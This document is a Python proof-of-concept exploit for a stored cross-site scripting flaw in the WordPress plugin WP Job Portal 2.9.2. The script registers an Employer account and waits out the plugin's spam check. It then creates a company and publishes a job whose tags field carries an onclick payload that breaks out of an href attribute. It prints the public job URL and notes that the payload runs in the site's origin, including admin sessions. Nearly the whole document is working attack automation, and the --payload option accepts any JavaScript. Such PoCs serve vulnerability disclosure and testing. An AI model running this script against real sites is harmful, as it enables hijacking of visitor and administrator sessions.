#!/usr/bin/env python3
"""
WP Job Portal 2.9.2 - Stored XSS via Job Tags (PoC)

This script registers an Employer account, creates a company, publishes a job
whose "tags" value breaks out of the href attribute, and finally prints the
public job URL where the stored XSS is rendered.

Usage:
    python3 poc.py --url=http://localhost/wordpress/
    python3 poc.py --url=http://localhost/wordpress/wp-job-portal-registration/

Optional (use an existing Employer account):
    python3 poc.py --url=http://localhost/wordpress/ \
        --username=myemployer --password='MyPassword123!'

Requires: requests  (pip install requests)
"""

import argparse
import datetime
import html
import random
import re
import string
import sys
import time
from html.parser import HTMLParser
from urllib.parse import urljoin, urlparse

try:
    import requests
except ImportError:
    sys.exit("[-] Missing dependency: requests. Install it with: pip install requests")

DEFAULT_PAYLOAD = 'x"/onclick="alert(document.domain)'

ATTR_RE = re.compile(r'([^\s=/>]+)(?:\s*=\s*(?:"([^"]*)"|\'([^\']*)\'|([^\s>]+)))?', re.S)


def attr_dict(raw):
    out = {}
    for m in ATTR_RE.finditer(raw):
        name = m.group(1).lower()
        value = next((g for g in m.groups()[1:] if g is not None), "")
        out[name] = html.unescape(value)
    return out


def strip_tags(value):
    return re.sub(r"<[^>]+>", "", value)


def parse_forms(page):
    """Return a list of {'attrs':..., 'fields':{...}, 'body':...} for each <form>."""
    forms = []
    for fm in re.finditer(r"<form\b([^>]*)>(.*?)</form>", page, re.S | re.I):
        attrs = attr_dict(fm.group(1))
        body = fm.group(2)
        fields = {}

        for im in re.finditer(r"<input\b([^>]*)>", body, re.S | re.I):
            a = attr_dict(im.group(1))
            name = a.get("name")
            if not name:
                continue
            typ = a.get("type", "text").lower()
            if typ in ("submit", "button", "reset", "file", "image"):
                continue
            if typ in ("checkbox", "radio"):
                if "checked" in a:
                    fields[name] = a.get("value", "on")
                continue
            fields[name] = a.get("value", "")

        for tm in re.finditer(r"<textarea\b([^>]*)>(.*?)</textarea>", body, re.S | re.I):
            a = attr_dict(tm.group(1))
            name = a.get("name")
            if name:
                fields[name] = html.unescape(tm.group(2))

        for sm in re.finditer(r"<select\b([^>]*)>(.*?)</select>", body, re.S | re.I):
            a = attr_dict(sm.group(1))
            name = a.get("name")
            if not name:
                continue
            selected = None
            first = None
            for om in re.finditer(r"<option\b([^>]*)>(.*?)</option>", sm.group(2), re.S | re.I):
                oa = attr_dict(om.group(1))
                text = html.unescape(strip_tags(om.group(2))).strip()
                value = oa.get("value", text)
                if first is None:
                    first = value
                if "selected" in oa:
                    selected = value
                    break
            fields[name] = selected if selected is not None else (first if first is not None else "")

        forms.append({"attrs": attrs, "fields": fields, "body": body})
    return forms


def find_form(forms, form_id=None, field=None):
    for form in forms:
        if form_id and form["attrs"].get("id") == form_id:
            return form
    if field:
        for form in forms:
            if field in form["fields"]:
                return form
    return forms[0] if forms else None


class AnchorParser(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.anchors = []
        self._current = None

    def handle_starttag(self, tag, attrs):
        if tag.lower() == "a":
            self._current = {"href": dict(attrs).get("href", ""), "text": ""}
            self.anchors.append(self._current)

    def handle_data(self, data):
        if self._current is not None:
            self._current["text"] += data

    def handle_endtag(self, tag):
        if tag.lower() == "a":
            self._current = None


def anchors(page):
    parser = AnchorParser()
    try:
        parser.feed(page)
    except Exception:
        pass
    for a in parser.anchors:
        a["text"] = re.sub(r"\s+", " ", a["text"]).strip()
    return parser.anchors


def normalize_base(url):
    parsed = urlparse(url if "://" in url else "http://" + url)
    path = parsed.path.rstrip("/")
    markers = [
        "/wp-job-portal-registration",
        "/wp-job-portal-employer-controlpanel",
        "/wp-job-portal-jobseeker-controlpanel",
        "/wp-login.php",
        "/wp-admin",
        "/job-board",
    ]
    for marker in markers:
        idx = path.find(marker)
        if idx >= 0:
            path = path[:idx]
            break
    base = f"{parsed.scheme}://{parsed.netloc}{path}".rstrip("/")
    return base


def random_suffix(n=6):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def post_form(session, page_url, form, overrides, timeout):
    data = dict(form["fields"])
    data.update(overrides)
    action = form["attrs"].get("action", "") or ""
    target = urljoin(page_url, action) if action else page_url
    return session.post(target, data=data, timeout=timeout, allow_redirects=True)


def get(session, url, timeout):
    return session.get(url, timeout=timeout, allow_redirects=True)


def main():
    ap = argparse.ArgumentParser(description="WP Job Portal 2.9.2 stored XSS PoC")
    ap.add_argument("--url", required=True, help="WordPress base URL or registration page URL")
    ap.add_argument("--username", help="Existing Employer username (skips registration)")
    ap.add_argument("--password", help="Existing Employer password (used with --username)")
    ap.add_argument("--email", help="Email for the new account (default: random@example.com)")
    ap.add_argument("--payload", default=DEFAULT_PAYLOAD, help="Tag payload (default: %(default)s)")
    ap.add_argument("--company-name", help="Company name (default: random)")
    ap.add_argument("--job-title", help="Job title (default: random)")
    ap.add_argument("--timeout", type=int, default=30)
    ap.add_argument("--insecure", action="store_true", help="Do not verify TLS certificates")
    args = ap.parse_args()

    base = normalize_base(args.url)
    suffix = random_suffix()
    username = args.username or f"xsspoc_{suffix}"
    password = args.password or f"Poc!{suffix}Aa9"
    email = args.email or f"{username}@example.com"
    company_name = args.company_name or f"PoC Corp {suffix}"
    job_title = args.job_title or f"Stored XSS PoC {suffix}"

    session = requests.Session()
    session.verify = not args.insecure
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (WP-Job-Portal-XSS-PoC)",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    })

    def log(msg):
        print(f"[*] {msg}")

    def ok(msg):
        print(f"[+] {msg}")

    def fail(msg):
        print(f"[-] {msg}")
        sys.exit(1)

    # ---------------------------------------------------------------- register
    if args.username and args.password:
        log(f"Using existing account: {username}")
        login_page = get(session, f"{base}/wp-login.php", args.timeout)
        login_form = find_form(parse_forms(login_page.text), field="log")
        if login_form is None:
            fail("Could not find the WordPress login form")
        resp = post_form(
            session,
            f"{base}/wp-login.php",
            login_form,
            {
                "log": username,
                "pwd": password,
                "wp-submit": "Log In",
                "redirect_to": f"{base}/wp-admin/",
                "testcookie": "1",
            },
            args.timeout,
        )
        logged_in = any(k.startswith("wordpress_logged_in") for k in session.cookies.get_dict())
        if not logged_in and "/wp-login.php" in resp.url:
            fail("Login failed (check --username/--password)")
        ok(f"Logged in as {username}")
    else:
        reg_url = f"{base}/wp-job-portal-registration/"
        resp = get(session, reg_url, args.timeout)
        forms = parse_forms(resp.text)
        reg_form = find_form(forms, form_id="wpjobportal_registration_form")
        if reg_form is None:
            home = get(session, f"{base}/", args.timeout)
            for a in anchors(home.text):
                if a["text"].lower() == "register" and a["href"]:
                    reg_url = urljoin(base + "/", a["href"])
                    resp = get(session, reg_url, args.timeout)
                    reg_form = find_form(parse_forms(resp.text), form_id="wpjobportal_registration_form")
                    if reg_form is not None:
                        break
        if reg_form is None:
            fail("Registration form not found. Account signup may be closed; use --username/--password.")

        log(f"Registering Employer account: {username}")
        # The plugin's built-in spam check rejects forms submitted in under 2 seconds.
        time.sleep(3)
        resp = post_form(
            session,
            reg_url,
            reg_form,
            {
                "wpjobportal_user_first": "PoC",
                "wpjobportal_user_last": "Attacker",
                "wpjobportal_user_login": username,
                "wpjobportal_user_email": email,
                "wpjobportal_user_pass": password,
                "wpjobportal_user_pass_confirm": password,
                "jobs_role": "1",
                "jobs_notfromourform": "1",
            },
            args.timeout,
        )
        success = "successfully created" in resp.text.lower() or "employer-controlpanel" in resp.url
        if not success:
            snippet = re.sub(r"\s+", " ", resp.text)
            fail(f"Registration failed. Response: {snippet[:400]}")
        ok(f"Employer account created: {username} / {password}")

    # ---------------------------------------------------------- employer panel
    if "wp-job-portal-employer-controlpanel" in resp.url:
        panel_url = re.sub(r"\?.*$", "", resp.url).rstrip("/") + "/"
    else:
        panel_url = f"{base}/wp-job-portal-employer-controlpanel/"
        panel_resp = get(session, panel_url, args.timeout)
        if "Add Job" not in panel_resp.text and "Add job" not in panel_resp.text:
            fail(f"Employer control panel not reachable at {panel_url}")
    log(f"Employer panel: {panel_url}")

    # ------------------------------------------------------------- add company
    panel_resp = get(session, panel_url, args.timeout)
    company_url = None
    has_company = False
    for a in anchors(panel_resp.text):
        if "add company" in a["text"].lower() and "add-company" in a["href"]:
            company_url = urljoin(panel_url, a["href"])
            break
        if "edit company" in a["text"].lower() and "add-company" in a["href"]:
            has_company = True

    if has_company and not company_url:
        log("Account already has a company; reusing it")
    else:
        if not company_url:
            company_url = urljoin(panel_url, "add-company/")

        company_page = get(session, company_url, args.timeout)
        company_form = find_form(parse_forms(company_page.text), form_id="wpjobportal-form", field="name")
        if company_form is None:
            fail("Company form not found")

        log(f"Creating company: {company_name}")
        company_resp = post_form(
            session,
            company_url,
            company_form,
            {
                "name": company_name,
                "url": base + "/",
                "contactemail": email,
                "tagline": "Security research",
                "description": "Company created by the WP Job Portal XSS PoC.",
                "address1": "123 PoC Street",
            },
            args.timeout,
        )
        if "company saved" not in company_resp.text.lower() and "my-companies" not in company_resp.url:
            fail("Company creation failed. Is company auto-approval enabled?")

    # ----------------------------------------------------------------- add job
    panel_resp = get(session, panel_url, args.timeout)
    job_url = None
    for a in anchors(panel_resp.text):
        if "add job" in a["text"].lower() and "add-job" in a["href"]:
            job_url = urljoin(panel_url, a["href"])
            break
    if not job_url:
        job_url = urljoin(panel_url, "add-job/")

    job_page = get(session, job_url, args.timeout)
    job_form = find_form(parse_forms(job_page.text), form_id="wpjobportal-form", field="title")
    if job_form is None:
        fail("Job form not found")

    # Pick a valid category from the form's category <select>.
    category = job_form["fields"].get("jobcategory", "")
    cat_block = re.search(r'<select[^>]*name="jobcategory"[^>]*>(.*?)</select>', job_page.text, re.S | re.I)
    if cat_block:
        options = []
        for om in re.finditer(r'<option\b([^>]*)>(.*?)</option>', cat_block.group(1), re.S | re.I):
            oa = attr_dict(om.group(1))
            text = html.unescape(strip_tags(om.group(2))).strip()
            if oa.get("value"):
                options.append((oa["value"], text))
        if options:
            preferred = [o for o in options if "computer" in o[1].lower()]
            category = (preferred[0] if preferred else options[0])[0]

    company_id = job_form["fields"].get("companyid", "")
    if not company_id:
        fail("No company id in the job form. Is the company approved?")

    stoppublishing = (datetime.date.today() + datetime.timedelta(days=365)).isoformat()
    log(f"Publishing job: {job_title}")
    log(f"Injecting tags payload: {args.payload}")

    job_resp = post_form(
        session,
        job_url,
        job_form,
        {
            "title": job_title,
            "jobcategory": category,
            "companyid": company_id,
            "jobtype": job_form["fields"].get("jobtype", "1") or "1",
            "jobstatus": "1",
            "workplace_type": "3",          # Remote: avoids the city requirement
            "city": "",
            "stoppublishing": stoppublishing,
            "noofjobs": "1",
            "tags": args.payload,
            "description": "<p>Stored XSS PoC job.</p>",
            "is_urgent": "0",
            "sendemail": "0",
            "draft": "0",
        },
        args.timeout,
    )
    if "job saved" not in job_resp.text.lower() and "my-jobs" not in job_resp.url:
        fail("Job creation failed")

    # --------------------------------------------------------- find public URL
    panel_resp = get(session, panel_url, args.timeout)
    jobs_page_url = None
    for a in anchors(panel_resp.text):
        if a["text"].lower() == "jobs" and "job-board" in a["href"]:
            jobs_page_url = urljoin(base + "/", a["href"])
            break
    if not jobs_page_url:
        jobs_page_url = f"{base}/job-board/"

    jobs_page = get(session, jobs_page_url, args.timeout)
    detail_url = None
    for a in anchors(jobs_page.text):
        if a["text"] == job_title and a["href"]:
            detail_url = urljoin(jobs_page_url, a["href"])
            break

    if not detail_url:
        fail("Job was saved but its public URL could not be found. Check the Jobs page / moderation settings.")

    detail = get(session, detail_url, args.timeout)
    tags_html = ""
    m = re.search(r'<div[^>]*id="wpjobportal_jstags".*?</a>\s*</div>', detail.text, re.S)
    if m:
        tags_html = re.sub(r"\s+", " ", m.group(0)).strip()

    if "onclick=" in tags_html or 'onclick="alert(document.domain)"' in detail.text:
        ok("Stored XSS is present in the public job page")
    else:
        fail("Job page loaded, but the onclick payload was not found")

    print()
    ok(f"Job URL: {detail_url}")
    print(f"[*] Payload stored in tags: {args.payload}")
    if tags_html:
        print(f"[*] Rendered HTML: {tags_html[:500]}")
    print()
    print("[!] Open the job URL in a browser and click the tag to execute the payload.")
    print("[!] The payload runs in the origin of the WordPress site, including in an admin session.")


if __name__ == "__main__":
    main()
